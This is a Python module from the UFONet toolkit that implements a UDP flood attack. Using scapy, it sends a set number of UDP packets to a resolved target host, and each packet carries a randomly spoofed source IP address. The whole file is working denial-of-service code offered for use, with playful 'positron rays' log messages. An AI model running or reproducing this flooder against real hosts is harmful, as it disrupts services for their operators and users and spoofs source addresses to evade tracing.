#!/usr/bin/env python3 
# -*- coding: utf-8 -*-"
"""
This file is part of the UFONet project, https://ufonet.03c8.net

Copyright (c) 2013/2026 | psy <epsylon@riseup.net>

You should have received a copy of the GNU General Public License along
with UFONet; if not, write to the Free Software Foundation, Inc., 51
Franklin St, Fifth Floor, Boston, MA  02110-1301  USA
"""
from core.mods._attack_common import AttackConfig, AttackError, resolve_target_ip
from core._target import target_host_port
import sys, random, socket
from urllib.parse import urlparse
try:
    from scapy.all import *
except ImportError:
    from core._ensure import ensure
    if ensure('scapy.all', 'scapy') is None:
        print("\nError importing: scapy lib.\n")
        sys.exit(2)
    from scapy.all import *

# UFONet UDP flooder (UFOUDP)
def randIP():
    ip = ".".join(map(str, (random.randint(0,255)for _ in range(4))))
    return ip

def randInt():
    x = random.randint(1,65535) # TCP ports
    return x

def ufoudpize(ip, sport, rounds, cfg=None):
    cfg = cfg if cfg is not None else AttackConfig()
    n=0
    try:
        for x in range (0,int(rounds)):
            n=n+1
            IP_p = IP()
            IP_p.src = randIP()
            try:
                IP_p.dst = ip
            except Exception:
                print("[Error] [AI] [UFOUDP] Imposible to resolve IP from 'target' -> [Aborting!]\n")
                break
            try:
                send(IP_p/UDP(), verbose=0)
                print("[Info] [AI] [UFOUDP] Firing 'positron rays' ["+str(n)+"] -> [SHOOTING!]")
                cfg.pace(default=1.0)
            except Exception:
                print("[Error] [AI] [UFOUDP] Failed to engage with 'positron rays' ["+str(n)+"]")
    except Exception:
        print("[Error] [AI] [UFOUDP] Failing to engage... -> Is still target online? -> [Checking!]")

class UFOUDP(object):
    def attacking(self, target, rounds, config=None):
        cfg = config if config is not None else AttackConfig()
        print("[Info] [AI] UDP (UFOUDP) is ready to fire: [" , rounds, "positron rays ]")
        target, sport = target_host_port(target)
        try:
            ip = resolve_target_ip(target, allow_private=cfg.allow_private)
        except AttackError as _gate:
            print("[Error] [AI] [UFOUDP] " + str(_gate))
            return
        ufoudpize(ip, sport, rounds, cfg) # attack with UFOUDP using threading
